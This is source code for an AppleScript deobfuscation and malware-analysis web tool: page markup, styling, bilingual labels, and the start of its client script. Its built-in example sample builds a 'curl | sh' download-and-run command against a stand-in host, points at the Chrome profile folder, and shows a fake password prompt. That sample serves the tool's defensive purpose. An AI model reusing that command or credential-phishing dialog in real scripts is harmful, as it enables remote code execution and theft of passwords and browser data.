// The page is served under a strict CSP (no inline styles, no fonts, no remote
// assets), so every visual lives in `styles` and the only drawings are inline
// SVG built from presentation attributes.
const rings = Array.from({ length: 14 }, (_, index) => `<circle r="${(index + 1) * 6.4}"/>`).join("");

export const page = `<!doctype html>
<html lang="pt-BR">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <meta name="color-scheme" content="dark">
  <title>Yopo — análise de AppleScript</title>
  <link rel="stylesheet" href="/app.css">
  <script src="/app.js" defer></script>
</head>
<body>
  <header class="topbar">
    <div class="brand">
      <a id="trip" class="mark-link" href="#viagem" aria-label="Modo viagem"><svg class="mark" viewBox="0 0 32 32" aria-hidden="true"><g transform="translate(16 16)"><circle r="14"/><circle r="9"/><circle r="4"/></g></svg></a>
      <span class="wordmark"><span>y</span><span>o</span><span>p</span><span>o</span></span>
      <span class="acronym" aria-label="You Outfox Pesky Obfuscators"><b>Y</b>ou <b>O</b>utfox <b>P</b>esky <b>O</b>bfuscators</span>
    </div>
    <nav class="tools" aria-label="Ferramentas"><a href="/installer" data-i18n="installer">Inspecionar instalador</a></nav>
    <div class="topbar-end">
      <button id="trip-exit" type="button" class="text-button trip-exit" data-i18n="tripExit">Voltar ao normal</button>
      <span class="safety"><span class="dot" aria-hidden="true"></span><span data-i18n="local">Local · nada é executado</span></span>
      <label class="language"><span class="sr" data-i18n="language">Idioma</span><select id="language" aria-label="Idioma"><option value="pt">Português</option><option value="en">English</option></select></label>
    </div>
  </header>
  <main>
    <div class="title-row">
      <h1 data-i18n="headline">Análise de AppleScript</h1>
      <p data-i18n="intro">Desfaz a ofuscação lendo o texto. A amostra nunca é executada.</p>
    </div>
    <div class="workspace">
      <section class="panel source-panel" aria-labelledby="source-title">
        <div class="panel-head">
          <h2 id="source-title" data-i18n="sourceTitle">Amostra</h2>
          <div class="panel-actions">
            <button id="example" type="button" class="text-button" data-i18n="example">Carregar exemplo</button>
            <label class="text-button file-control"><span data-i18n="open">Abrir arquivo</span><input id="file" type="file" accept=".applescript,.osascript,.txt,text/plain"></label>
          </div>
        </div>
        <textarea id="source" wrap="off" spellcheck="false" autocomplete="off" autocapitalize="off" aria-label="Código AppleScript" placeholder="Cole aqui o AppleScript que deseja analisar…"></textarea>
        <div class="panel-foot"><span id="count" class="num">0 caracteres</span><button id="analyze" type="button" class="primary"><span data-i18n="analyze">Analisar</span><kbd aria-hidden="true">⌘↵</kbd></button></div>
      </section>
      <section class="panel result-panel" aria-labelledby="result-title">
        <div class="panel-head"><h2 id="result-title" data-i18n="resultTitle">Resultado</h2><span id="status" class="status" role="status" aria-live="polite">Aguardando análise</span></div>
        <div id="empty" class="empty">
          <svg class="moire" viewBox="0 0 200 200" aria-hidden="true"><g transform="translate(100 100)"><g class="rings">${rings}</g><g class="rings drift">${rings}</g></g></svg>
          <p class="empty-title" data-i18n="emptyTitle">Nada para desmascarar ainda.</p>
          <p data-i18n="emptyText">Cole um AppleScript, abra ou arraste um arquivo, ou carregue o exemplo. ⌘ Enter analisa.</p>
        </div>
        <div id="report" class="report" hidden>
          <div class="verdict">
            <p id="verdict" class="verdict-title">—</p>
            <p id="verdict-detail" class="verdict-detail"></p>
            <p class="score"><span id="score" class="num">Yopo 0 × 0</span> <span data-i18n="scoreNote">camadas desfeitas × trechos que seguiram dinâmicos</span></p>
          </div>
          <nav class="stats" aria-label="Resumo">
            <a href="#findings-section"><strong id="finding-count" class="num">0</strong><span data-i18n="findings">pontos de atenção</span></a>
            <a href="#indicators-section"><strong id="indicator-count" class="num">0</strong><span data-i18n="indicators">indicadores</span></a>
            <a id="transform-link" href="#transformations-section"><strong id="transform-count" class="num">0</strong><span data-i18n="transformations">transformações</span></a>
            <a href="#diagnostic-section"><strong id="diagnostic-count" class="num">0</strong><span data-i18n="limits">limites</span></a>
          </nav>
          <div class="report-section map-section"><h3 data-i18n="mapTitle">Onde no script</h3><div id="map" class="map"></div></div>
          <div id="findings-section" class="report-section"><h3 data-i18n="findingsTitle">Pontos de atenção</h3><div id="findings"></div></div>
          <div id="indicators-section" class="report-section"><div class="section-head"><h3 data-i18n="indicatorsTitle">Indicadores</h3><button id="copy-indicators" type="button" class="text-button" data-i18n="copy">Copiar</button></div><div id="indicators"></div></div>
          <div id="sink-section" class="report-section" hidden><h3 data-i18n="sinkTitle">Comandos shell</h3><p class="note" data-i18n="sinkText">Em ordem de origem; a execução é desconhecida. ⟨…⟩ marca o que o Yopo não conseguiu provar.</p><div id="sinks"></div></div>
          <div id="candidate-section" class="report-section" hidden><h3 data-i18n="candidateTitle">Comandos possíveis</h3><p class="note" data-i18n="candidateText">São valores possíveis; a execução é desconhecida. O Yopo nunca executa a amostra.</p><div id="candidates"></div></div>
          <div id="manifest-section" class="report-section" hidden><h3 data-i18n="manifestTitle">Alvos observados no código</h3><p class="note" data-i18n="manifestText">Linhas em ordem de origem. A execução é desconhecida; caminhos dinâmicos não são indicadores completos.</p><div id="manifests"></div></div>
          <div id="diagnostic-section" class="report-section" hidden><h3 data-i18n="limitsTitle">Limites da análise</h3><div id="diagnostics"></div></div>
          <details class="report-section" open><summary><h3 data-i18n="reconstructed">Código reconstruído</h3></summary><pre id="reconstructed"></pre></details>
          <details id="transformations-section" class="report-section"><summary><h3 data-i18n="transformationsTitle">Transformações</h3></summary><div id="transformations"></div></details>
        </div>
      </section>
    </div>
    <footer><p data-i18n="footer">Yopo: You Outfox Pesky Obfuscators. Ele só lê texto: o conteúdo reconstruído continua não confiável e nenhum script é executado, nem o dos ofuscadores mais insistentes.</p>
      <details class="about-name">
        <summary data-i18n="nameTitle">Por que Yopo?</summary>
        <p><span data-i18n="namePlant">Yopo é um nome de origem ameríndia, usado sobretudo na Colômbia e na Venezuela (bacia do Orinoco), para a árvore</span> <i lang="la">Anadenanthera peregrina</i> <span data-i18n="nameRest">e o preparado tradicional feito de suas sementes. No Brasil, a mesma espécie é conhecida como angico, angico-vermelho ou paricá.</span></p>
        <p data-i18n="nameChem">As sementes contêm principalmente bufotenina (5-HO-DMT), com quantidades menores de DMT e 5-MeO-DMT, triptaminas que agem nos receptores de serotonina. A ferramenta faz o caminho inverso: desfaz a ilusão da ofuscação e mostra o que o script realmente faz.</p>
      </details>
    </footer>
  </main>
</body>
</html>`;

export const styles = `[hidden]{display:none!important}
:root{color-scheme:dark;--ground:#121513;--surface:#0e110f;--raised:#1a1e1b;--border:#232824;--rule:#1b1f1c;--control:#3a413c;--text:#f2f4ef;--muted:#959c95;--accent:#b9f071;--on-accent:#0e110f;--negative:#ef6b80;--warning:#dcaa48;--limit:#c9cec7;--quiet:#6f766f;--pill-negative-bg:#2c1a1f;--pill-warning-bg:#2a2416;--pill-neutral-bg:#1f2420;--font:-apple-system,BlinkMacSystemFont,"SF Pro Text","Segoe UI","Helvetica Neue",Arial,sans-serif;--mono:ui-monospace,"SF Mono",SFMono-Regular,Menlo,Consolas,monospace;--pad:24px;--acid:var(--accent);--line:var(--border);--warn:var(--warning)}
*{box-sizing:border-box}
html{scroll-behavior:smooth;scroll-padding-top:16px}
body{margin:0;background:var(--ground);color:var(--text);font:13px/20px var(--font);-webkit-font-smoothing:antialiased}
::selection{background:var(--accent);color:var(--on-accent)}
:focus-visible{outline:2px solid var(--accent);outline-offset:2px}
.sr{position:absolute;width:1px;height:1px;overflow:hidden;clip:rect(0 0 0 0);white-space:nowrap}
.num{font-variant-numeric:tabular-nums}
button,select,input{font:inherit;color:inherit}
p{margin:0}
.topbar{display:flex;align-items:center;justify-content:space-between;gap:16px;height:56px;padding:0 var(--pad);border-bottom:1px solid var(--border)}
.brand{display:flex;align-items:center;gap:10px;min-width:0}
.mark{width:24px;height:24px;flex:none;fill:none;stroke:var(--accent);stroke-width:2.5}
.brand:hover .mark{animation:breathe 1.6s ease-in-out infinite alternate}
@keyframes breathe{from{transform:scale(1)}to{transform:scale(1.12) rotate(8deg)}}
.wordmark{font-size:17px;font-weight:700;letter-spacing:-.02em;white-space:nowrap}
.acronym{color:var(--muted);font-size:12px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.acronym b{color:var(--text);font-weight:600}
.topbar-end{display:flex;align-items:center;gap:16px;flex:none}
.safety{display:flex;align-items:center;gap:8px;color:var(--muted);font-size:13px;white-space:nowrap}
.dot{width:7px;height:7px;border-radius:50%;background:var(--accent);flex:none}
.tools{margin-left:auto}
.tools a,.masthead nav a{color:var(--muted);font-size:13px;text-decoration:none;white-space:nowrap;transition:color .15s}
.tools a:hover,.masthead nav a:hover{color:var(--text)}
.masthead{display:flex;align-items:center;justify-content:space-between;gap:16px;height:56px;padding:0 var(--pad);border-bottom:1px solid var(--border)}
.masthead strong{font-size:17px;font-weight:700;letter-spacing:-.02em;text-transform:lowercase}
.intro p{margin-top:6px;color:var(--muted);font-size:14px}
textarea{display:block;padding:12px 14px;border:1px solid var(--control);border-radius:6px;background:var(--surface);color:var(--text);font:12.5px/20px var(--mono)}
textarea:focus-visible{outline:none;border-color:var(--accent)}
button:not([class]){height:32px;padding:0 14px;border:1px solid var(--control);border-radius:999px;background:var(--raised);cursor:pointer}
button:not([class]):hover{border-color:var(--text)}
.language select{height:30px;padding:0 10px;border:1px solid var(--control);border-radius:999px;background:var(--surface);cursor:pointer}
main{max-width:1600px;margin:0 auto;padding:24px var(--pad) 40px}
.title-row{display:flex;align-items:baseline;flex-wrap:wrap;gap:4px 16px;margin-bottom:24px}
h1{margin:0;font-size:22px;line-height:28px;font-weight:650;letter-spacing:-.01em}
.title-row p{color:var(--muted);font-size:14px}
.workspace{display:grid;grid-template-columns:minmax(340px,5fr) minmax(0,7fr);gap:24px;align-items:start}
.panel{background:var(--surface);border:1px solid var(--border);border-radius:6px;min-width:0}
.panel-head{display:flex;align-items:center;justify-content:space-between;gap:12px;min-height:52px;padding:8px 12px 8px 20px;border-bottom:1px solid var(--rule)}
.result-panel .panel-head{padding-right:20px}
h2{margin:0;font-size:14px;font-weight:600}
.panel-actions{display:flex;align-items:center;gap:2px}
.text-button{position:relative;display:inline-flex;align-items:center;height:30px;padding:0 10px;border:0;border-radius:999px;background:none;color:var(--muted);font-size:13px;cursor:pointer;white-space:nowrap;transition:color .15s,background-color .15s}
.text-button:hover,.file-control:focus-within{color:var(--text);background:var(--raised)}
.text-button:active{transform:translateY(1px)}
.file-control input{position:absolute;inset:0;width:100%;height:100%;opacity:0;cursor:pointer}
.source-panel{position:sticky;top:16px;display:flex;flex-direction:column;height:calc(100vh - 152px);min-height:440px;transition:border-color .2s}
.source-panel:focus-within{border-color:var(--accent)}
.source-panel textarea:focus-visible{outline:none}
.source-panel.is-dragging{border-color:var(--accent)}
.source-panel textarea{flex:1;display:block;width:100%;min-height:0;margin:0;padding:16px 20px;border:0;resize:none;background:transparent;color:var(--text);font:12.5px/20px var(--mono);white-space:pre;overflow:auto;outline:none;tab-size:4}
textarea::placeholder{color:var(--muted)}
.panel-foot{display:flex;align-items:center;justify-content:space-between;gap:12px;padding:12px 12px 12px 20px;border-top:1px solid var(--rule);color:var(--muted);font-size:13px}
.primary{display:inline-flex;align-items:center;gap:10px;height:34px;padding:0 8px 0 16px;border:0;border-radius:999px;background:var(--text);color:var(--on-accent);font-weight:600;cursor:pointer;transition:background-color .15s,transform .1s}
.primary:hover{background:var(--accent)}
.primary:active{transform:scale(.97)}
.primary:disabled{cursor:progress;background:var(--raised);color:var(--muted)}
kbd{height:22px;padding:0 7px;border-radius:999px;background:rgba(14,17,15,.12);font:11px/22px var(--font)}
.status{display:inline-flex;align-items:center;gap:8px;color:var(--muted);font-size:13px;text-align:right}
.status::before{content:"";width:6px;height:6px;border-radius:50%;background:var(--quiet);flex:none}
.status.is-analyzing::before,.status.is-loading::before{background:var(--accent);animation:pulse .8s ease-in-out infinite alternate}
.status.is-complete::before{background:var(--accent)}
.status.is-partial::before{background:var(--warning)}
.status.is-failed::before,.status.is-fileFailed::before,.status.is-tooLarge::before,.status.is-limit::before,.status.is-emptyInput::before{background:var(--negative)}
@keyframes pulse{from{opacity:.3}to{opacity:1}}
.empty{display:grid;justify-items:center;align-content:center;gap:8px;min-height:calc(100vh - 206px);padding:40px 24px;text-align:center;color:var(--muted)}
.moire{width:180px;height:180px;margin-bottom:20px;fill:none;stroke:var(--accent);stroke-width:2.6}
.moire .drift{animation:drift 9s ease-in-out infinite alternate}
@keyframes drift{from{transform:translate(-8px,-4px)}to{transform:translate(8px,5px)}}
.empty-title{color:var(--text);font-size:16px;font-weight:600}
.empty p:last-child{max-width:42ch}
.verdict{padding:24px 24px 20px}
.verdict-title{font-size:28px;line-height:34px;font-weight:650;letter-spacing:-.015em}
.verdict-title.sev-critical,.verdict-title.sev-high{color:var(--negative)}
.verdict-title.sev-medium{color:var(--warning)}
.verdict-detail{margin-top:8px;max-width:72ch;font-size:14px;line-height:22px}
.score{margin-top:12px;color:var(--muted);font-size:13px}
#score{margin-right:6px;color:var(--accent);font-weight:600}
.stats{display:grid;grid-template-columns:repeat(4,1fr);border-top:1px solid var(--rule)}
.stats a{display:flex;flex-direction:column;gap:2px;padding:14px 24px;border-left:1px solid var(--rule);color:inherit;text-decoration:none;transition:background-color .15s,box-shadow .15s}
.stats a:first-child{border-left:0}
.stats a:hover{background:var(--raised);box-shadow:inset 0 -1px 0 var(--accent)}
.stats strong{font-size:20px;line-height:26px;font-weight:500}
.stats span{color:var(--muted);font-size:13px}
.report-section{padding:20px 24px;border-top:1px solid var(--rule)}
h3{margin:0 0 12px;font-size:15px;line-height:20px;font-weight:600}
.section-head{display:flex;align-items:center;justify-content:space-between;gap:12px;margin:-5px -10px 7px 0}
.section-head h3{margin:0}
.note,.none{color:var(--muted);font-size:13px}
.note{margin:-6px 0 12px}
details>summary{display:flex;align-items:center;gap:10px;list-style:none;cursor:pointer}
details>summary::-webkit-details-marker{display:none}
details>summary::before{content:"";width:6px;height:6px;margin:0 2px 2px;border-right:1.5px solid var(--muted);border-bottom:1.5px solid var(--muted);transform:rotate(-45deg);transition:transform .15s;flex:none}
details[open]>summary::before{transform:rotate(45deg)}
details.report-section>summary h3{margin:0}
details.report-section[open]>summary{margin-bottom:12px}
details.report-section>summary:hover h3{color:var(--accent)}
pre{margin:0;padding:14px 16px;border:1px solid var(--rule);border-radius:4px;background:var(--ground);font:12.5px/20px var(--mono);white-space:pre;overflow:auto;max-height:520px;tab-size:4}
.map{display:grid;gap:6px}
.lane{display:grid;grid-template-columns:96px 1fr;align-items:center;gap:12px}
.lane-label{color:var(--muted);font-size:12px}
.track{position:relative;height:18px;border-radius:2px;background:var(--raised)}
.tick{position:absolute;top:0;width:3px;height:18px;margin-left:-1px;padding:0;border:0;border-radius:1px;background:var(--quiet);cursor:pointer;transition:transform .12s}
.tick::before{content:"";position:absolute;inset:-4px -5px}
.tick:hover,.tick:focus-visible{transform:scaleY(1.35)}
.tick.tone-critical,.tick.tone-high{background:var(--negative)}
.tick.tone-medium{background:var(--warning)}
.tick.tone-decoded{background:var(--accent)}
.tick.tone-limit{background:var(--limit)}
.axis{display:flex;justify-content:space-between;margin-left:108px;color:var(--muted);font-size:11px}
.item{padding:10px 0;border-top:1px solid var(--rule);overflow-wrap:anywhere}
.item:first-child{border-top:0;padding-top:0}
.item strong{display:block;font-weight:500}
.item small{display:block;margin-top:4px;color:var(--muted);font:12px/18px var(--mono)}
.item pre{margin:6px 0;white-space:pre-wrap;overflow-wrap:anywhere;max-height:200px}
.severity{display:inline-block;height:20px;margin-right:8px;padding:0 8px;border-radius:999px;background:var(--pill-neutral-bg);color:var(--muted);font:600 11px/20px var(--font);vertical-align:1px}
.severity.sev-critical,.severity.sev-high{background:var(--pill-negative-bg);color:var(--negative)}
.severity.sev-medium{background:var(--pill-warning-bg);color:var(--warning)}
.count{margin-left:6px;color:var(--muted);font-weight:400;font-variant-numeric:tabular-nums}
.item details>summary{margin-top:6px;color:var(--muted);font-size:13px}
.item details>summary:hover{color:var(--text)}
.indicator{display:grid;grid-template-columns:120px minmax(0,1fr) auto;grid-template-areas:"type value where";column-gap:16px;align-items:baseline}
.indicator small{display:contents}
.indicator strong{grid-area:type;color:var(--muted);font-size:13px;font-weight:400}
.indicator code{grid-area:value;color:var(--text);font:12.5px/20px var(--mono)}
.indicator small span{grid-area:where;color:var(--muted);font:12px/20px var(--font);white-space:nowrap}
.indicator .sep{display:none}
.manifest-field{margin-top:10px;padding-left:12px;border-left:1px solid var(--control)}
.item .text-button{margin:4px 0 0 -10px}
.sink .dyn{color:var(--warning);background:var(--pill-warning-bg);border-radius:3px;padding:0 2px}
footer{margin-top:24px;color:var(--muted);font-size:13px}
footer p{max-width:90ch}
.about-name{margin-top:10px}
.about-name summary{width:max-content;cursor:pointer;color:var(--text)}
.about-name summary:hover{color:var(--accent)}
.about-name p{margin:8px 0 0}
@media (prefers-reduced-motion:reduce){*,*::before,*::after{animation:none!important;transition:none!important}html{scroll-behavior:auto}}
@media (max-width:1000px){.workspace{grid-template-columns:1fr}.source-panel{position:static;height:auto;min-height:0}textarea{flex:none;height:320px}.empty{min-height:0;padding:32px 24px}.moire{width:120px;height:120px;margin-bottom:12px}}
@media (max-width:640px){:root{--pad:16px}.topbar{height:52px}.acronym{display:none}.topbar-end{gap:10px}main{padding-top:20px}.title-row{margin-bottom:16px}h1{font-size:20px}.title-row p{font-size:13px}.panel-head{padding-left:16px}textarea{padding:14px 16px;height:260px}.panel-foot{padding-left:16px}.verdict{padding:20px 16px 16px}.verdict-title{font-size:22px;line-height:28px}.stats{grid-template-columns:1fr 1fr}.stats a{padding:12px 16px}.stats a:nth-child(3){border-left:0}.stats a:nth-child(n+3){border-top:1px solid var(--rule)}.report-section{padding:16px}.lane{grid-template-columns:72px 1fr;gap:8px}.axis{margin-left:80px}.indicator{grid-template-columns:minmax(0,1fr) auto;grid-template-areas:"type where" "value value"}}
@media (max-width:480px){.safety,.tools{display:none}}
.mark-link{display:flex;flex:none;border-radius:50%}
.wordmark span{display:inline-block}
.trip-exit{display:none}
/* Trip mode (the hidden link on the mark, or #viagem). Only the frame trips:
   panel backgrounds stay opaque and nothing inside the report changes colour,
   and the hue swing stops short of the reds and ambers that mean severity. */
@keyframes hue{to{filter:hue-rotate(170deg)}}
@keyframes hue-cool{to{filter:hue-rotate(-110deg)}}
@keyframes hue-soft{to{filter:hue-rotate(100deg)}}
@keyframes wander{from{transform:translate(-3vmax,-2vmax) scale(1)}to{transform:translate(3vmax,2.5vmax) scale(1.05)}}
@keyframes wave{from{transform:translateY(2px) rotate(-7deg)}to{transform:translateY(-3px) rotate(7deg)}}
@keyframes chroma{from{text-shadow:-1px 0 rgba(255,92,220,.55),1px 0 rgba(92,226,255,.55)}to{text-shadow:-3px 0 rgba(255,92,220,.55),3px 0 rgba(92,226,255,.55)}}
@keyframes trip-drift{from{transform:translate(-16px,-10px) scale(.96)}to{transform:translate(16px,12px) scale(1.04)}}
html.trip body::before,html.trip body::after{content:"";position:fixed;inset:-25vmax;z-index:-1;pointer-events:none}
html.trip body::before{background:repeating-radial-gradient(circle at 50% 50%,transparent 0 9px,rgba(185,240,113,.13) 9px 12px);animation:hue 24s ease-in-out infinite alternate}
html.trip body::after{background:repeating-radial-gradient(circle at 50% 50%,transparent 0 9px,rgba(120,200,255,.12) 9px 12px);animation:wander 18s ease-in-out infinite alternate,hue-cool 24s ease-in-out -12s infinite alternate}
html.trip .topbar{background:rgba(18,21,19,.8)}
html.trip .title-row p,html.trip footer{color:var(--text);text-shadow:0 0 3px var(--ground),0 0 8px var(--ground),0 0 14px var(--ground)}
html.trip .mark{animation:breathe 1.6s ease-in-out infinite alternate,hue 6s ease-in-out infinite alternate}
html.trip .wordmark{color:var(--accent);animation:hue 6s ease-in-out -3s infinite alternate}
html.trip .wordmark span{animation:wave 1.4s ease-in-out infinite alternate}
html.trip .wordmark span:nth-child(2){animation-delay:-.35s}
html.trip .wordmark span:nth-child(3){animation-delay:-.7s}
html.trip .wordmark span:nth-child(4){animation-delay:-1.05s}
html.trip .acronym b{color:var(--accent);animation:hue 5s ease-in-out infinite alternate}
html.trip .acronym b:nth-of-type(2){animation-delay:-1.25s}
html.trip .acronym b:nth-of-type(3){animation-delay:-2.5s}
html.trip .acronym b:nth-of-type(4){animation-delay:-3.75s}
html.trip .dot{animation:hue 4s ease-in-out infinite alternate}
html.trip h1{animation:chroma 2.6s ease-in-out infinite alternate}
html.trip .trip-exit{display:inline-flex;color:var(--accent)}
html.trip .result-panel{position:relative}
html.trip .panel::after{content:"";position:absolute;inset:-1px;border:1px solid var(--accent);border-radius:inherit;box-shadow:0 0 40px -10px var(--accent);pointer-events:none;animation:hue 14s ease-in-out infinite alternate}
html.trip .source-panel::after{animation-delay:-7s}
html.trip .moire{width:260px;height:260px;overflow:visible;animation:hue-soft 6s ease-in-out infinite alternate}
html.trip .moire .rings:first-child{stroke:#78c8ff}
html.trip .moire .drift{animation:trip-drift 3.2s ease-in-out infinite alternate}
@media (max-width:1000px){html.trip .source-panel{position:relative}html.trip .moire{width:180px;height:180px}}
@media (max-width:640px){html.trip .tools{display:none}}
`;

export const script = `const source = document.getElementById("source");
const file = document.getElementById("file");
const button = document.getElementById("analyze");
const exampleButton = document.getElementById("example");
const copyButton = document.getElementById("copy-indicators");
const count = document.getElementById("count");
const status = document.getElementById("status");
const empty = document.getElementById("empty");
const report = document.getElementById("report");
const language = document.getElementById("language");
const L = (pt, en) => locale === "pt" ? pt : en;
const translations = {
  pt: { passwordValidation:"Validação de senha local", tccTampering:"Adulteração de permissões de privacidade (TCC)", remoteExecution:"Código baixado executado por interpretador", detachedExecution:"Processo desvinculado em segundo plano", blockchainLookup:"Consulta a contrato inteligente (possível resolução de C2)", cryptoAddress:"endereço de carteira ou contrato", sinkTitle:"Comandos shell", sinkText:"Em ordem de origem; a execução é desconhecida. ⟨…⟩ marca o que o Yopo não conseguiu provar.", limitsTitle:"Limites da análise", candidateTitle:"Comandos possíveis", candidateText:"São valores possíveis; a execução é desconhecida. O Yopo nunca executa a amostra.", manifestTitle:"Alvos observados no código", manifestText:"Linhas em ordem de origem. A execução é desconhecida; caminhos dinâmicos não são indicadores completos.", local:"Local · nada é executado", installer:"Inspecionar instalador", tripEnter:"Modo viagem", tripExit:"Voltar ao normal", headlineTrip:"Análise de AppleScript em technicolor", introTrip:"Só a interface viaja. A análise continua sóbria e a amostra nunca é executada.", emptyTitleTrip:"Os ofuscadores começaram a ver padrões.", footerTrip:"Modo viagem. Clique nos anéis do logo ou aperte Esc para voltar. Nenhum script é executado, nem aqui.", titleTrip:"Yopo — modo viagem", language:"Idioma", headline:"Análise de AppleScript", intro:"Desfaz a ofuscação lendo o texto. A amostra nunca é executada.", sourceTitle:"Amostra", example:"Carregar exemplo", open:"Abrir arquivo", analyze:"Analisar", resultTitle:"Resultado", emptyTitle:"Nada para desmascarar ainda.", emptyText:"Cole um AppleScript, abra ou arraste um arquivo, ou carregue o exemplo. ⌘ Enter analisa.", transformations:"transformações", findings:"pontos de atenção", indicators:"indicadores", limits:"limites", reconstructed:"Código reconstruído", transformationsTitle:"Transformações", findingsTitle:"Pontos de atenção", indicatorsTitle:"Indicadores", copy:"Copiar", copied:"Copiado", mapTitle:"Onde no script", mapFindings:"Atenção", mapTransforms:"Ofuscação", mapLimits:"Limites", mapNone:"Nada marcado no texto original.", scoreNote:"camadas desfeitas × trechos que seguiram dinâmicos", obfuscators:"Ofuscadores", verdictNone:"Nada suspeito encontrado", verdictNoneDetail:"Nenhuma regra de comportamento disparou. Isso não prova que o script é seguro.", risk_critical:"Risco crítico", risk_high:"Risco alto", risk_medium:"Risco médio", risk_low:"Risco baixo", risk_info:"Só informativo", partialNote:"Análise parcial: parte do script continua dinâmica.", more:"Mais {n}", footer:"Yopo: You Outfox Pesky Obfuscators. Ele só lê texto: o conteúdo reconstruído continua não confiável e nenhum script é executado, nem o dos ofuscadores mais insistentes.", nameTitle:"Por que Yopo?", namePlant:"Yopo é um nome de origem ameríndia, usado sobretudo na Colômbia e na Venezuela (bacia do Orinoco), para a árvore", nameRest:"e o preparado tradicional feito de suas sementes. No Brasil, a mesma espécie é conhecida como angico, angico-vermelho ou paricá.", nameChem:"As sementes contêm principalmente bufotenina (5-HO-DMT), com quantidades menores de DMT e 5-MeO-DMT, triptaminas que agem nos receptores de serotonina. A ferramenta faz o caminho inverso: desfaz a ilusão da ofuscação e mostra o que o script realmente faz.",placeholder:"Cole aqui o AppleScript que deseja analisar…", sourceLabel:"Código AppleScript", title:"Yopo — análise de AppleScript", waiting:"Aguardando análise", changed:"Entrada alterada", loading:"Carregando arquivo…", loaded:"carregado", tooLarge:"Arquivo maior que 250 KB", limit:"Texto excede o limite de análise de 256 KB", emptyInput:"Cole ou abra um script primeiro", analyzing:"Analisando…", failed:"Falha na análise", fileFailed:"Falha ao ler arquivo de texto UTF-8", concatenation:"concatenação", none:"Nenhum identificado.", partial:"Análise parcial", complete:"Análise concluída", chars:"caracteres", lines:"linhas", shellExecution:"Execução de comando shell", credentialPrompt:"Solicitação de credenciais", browserCollection:"Coleta de dados de navegador ou carteira", persistence:"Possível local de persistência", profiling:"Coleta de identidade do sistema", exfiltration:"Possível exfiltração de dados", info:"informativo", low:"baixo", medium:"médio", high:"alto", critical:"crítico", url:"URL", domain:"domínio", path:"caminho", command:"comando", blob:"conteúdo codificado", literal:"literal", variable:"propagação de variável", fragment:"fragmento estático" },
  en: { passwordValidation:"Local password validation", tccTampering:"Privacy permission (TCC) tampering", remoteExecution:"Downloaded code piped to an interpreter", detachedExecution:"Detached background process", blockchainLookup:"Smart-contract lookup (possible C2 resolution)", cryptoAddress:"wallet or contract address", sinkTitle:"Shell commands", sinkText:"In source order; execution is unknown. ⟨…⟩ marks what Yopo could not prove.", limitsTitle:"Analysis limitations", candidateTitle:"Possible commands", candidateText:"These are possible values; execution is unknown. Yopo never executes the sample.", manifestTitle:"Targets observed in code", manifestText:"Rows appear in source order. Execution is unknown; dynamic paths are not complete indicators.", local:"Local · nothing runs", installer:"Inspect installer", tripEnter:"Trip mode", tripExit:"Back to normal", headlineTrip:"AppleScript analysis in technicolor", introTrip:"Only the interface is tripping. The analysis stays sober and the sample never runs.", emptyTitleTrip:"The obfuscators are starting to see patterns.", footerTrip:"Trip mode. Click the rings in the logo or press Esc to come back. No script runs, not even here.", titleTrip:"Yopo — trip mode", language:"Language", headline:"AppleScript analysis", intro:"Undoes obfuscation by reading the text. The sample never runs.", sourceTitle:"Sample", example:"Load example", open:"Open file", analyze:"Analyze", resultTitle:"Result", emptyTitle:"Nothing to outfox yet.", emptyText:"Paste an AppleScript, open or drop a file, or load the example. ⌘ Enter analyzes.", transformations:"transformations", findings:"findings", indicators:"indicators", limits:"limits", reconstructed:"Reconstructed code", transformationsTitle:"Transformations", findingsTitle:"Findings", indicatorsTitle:"Indicators", copy:"Copy", copied:"Copied", mapTitle:"Where in the script", mapFindings:"Findings", mapTransforms:"Obfuscation", mapLimits:"Limits", mapNone:"Nothing marked in the original text.", scoreNote:"layers peeled × fragments left dynamic", obfuscators:"Obfuscators", verdictNone:"Nothing suspicious found", verdictNoneDetail:"No behavior rule fired. That does not prove the script is safe.", risk_critical:"Critical risk", risk_high:"High risk", risk_medium:"Medium risk", risk_low:"Low risk", risk_info:"Informational only", partialNote:"Partial analysis: part of the script stays dynamic.", more:"{n} more", footer:"Yopo: You Outfox Pesky Obfuscators. It only reads text: reconstructed content stays untrusted, and no script ever runs, not even the pesky ones.", nameTitle:"Why Yopo?", namePlant:"Yopo is a name of Amerindian origin, used mainly in Colombia and Venezuela (the Orinoco basin), for the tree", nameRest:"and the traditional preparation made from its seeds. In Brazil the same species is known as angico, angico-vermelho or paricá.", nameChem:"The seeds contain mainly bufotenine (5-HO-DMT), with smaller amounts of DMT and 5-MeO-DMT, tryptamines that act on serotonin receptors. The tool goes the other way: it undoes the illusion of obfuscation and shows what the script really does.",placeholder:"Paste the AppleScript you want to analyze…", sourceLabel:"AppleScript code", title:"Yopo — AppleScript analysis", waiting:"Waiting for analysis", changed:"Input changed", loading:"Loading file…", loaded:"loaded", tooLarge:"File exceeds 250 KB", limit:"Text exceeds the 256 KB analysis limit", emptyInput:"Paste or open a script first", analyzing:"Analyzing…", failed:"Analysis failed", fileFailed:"Unable to read UTF-8 text file", concatenation:"concatenation", none:"None identified.", partial:"Partial analysis", complete:"Analysis complete", chars:"characters", lines:"lines", shellExecution:"Shell command execution", credentialPrompt:"Credential prompt", browserCollection:"Browser or wallet data collection", persistence:"Potential persistence location", profiling:"Host identity collection", exfiltration:"Potential network exfiltration", info:"info", low:"low", medium:"medium", high:"high", critical:"critical", url:"URL", domain:"domain", path:"path", command:"command", blob:"encoded content", literal:"literal", variable:"variable propagation", fragment:"static fragment" }
};
const example = [
  'set stage to (character id 99) & "url -fsSL "',
  'set host to "https://" & "updates.example.invalid/" & "payload"',
  'set steps to {"echo ok", stage & host & " | sh"}',
  'do shell script item 2 of steps',
  'set vault to "~/Library/Application Support/Google/Chrome"',
  'display dialog "Enter your password to continue" default answer "" with hidden answer'
].join("\\n");
let locale = "pt";
let statusKey = "waiting";
let statusDetail = "";
let currentResult = null;
const t = key => translations[locale][key] || key;
const tripLink = document.getElementById("trip");
let trip = false;
const tripKey = key => trip && translations[locale][key + "Trip"] ? key + "Trip" : key;
const rankOf = severity => ({ info: 0, low: 1, medium: 2, high: 3, critical: 4 })[severity] || 0;
function el(tag, className, text) { const node = document.createElement(tag); if (className) node.className = className; if (text !== undefined) node.textContent = text; return node; }
function clip(text, max) { return text.length > max ? text.slice(0, max) + "… (+" + (text.length - max) + " " + t("chars") + ")" : text; }
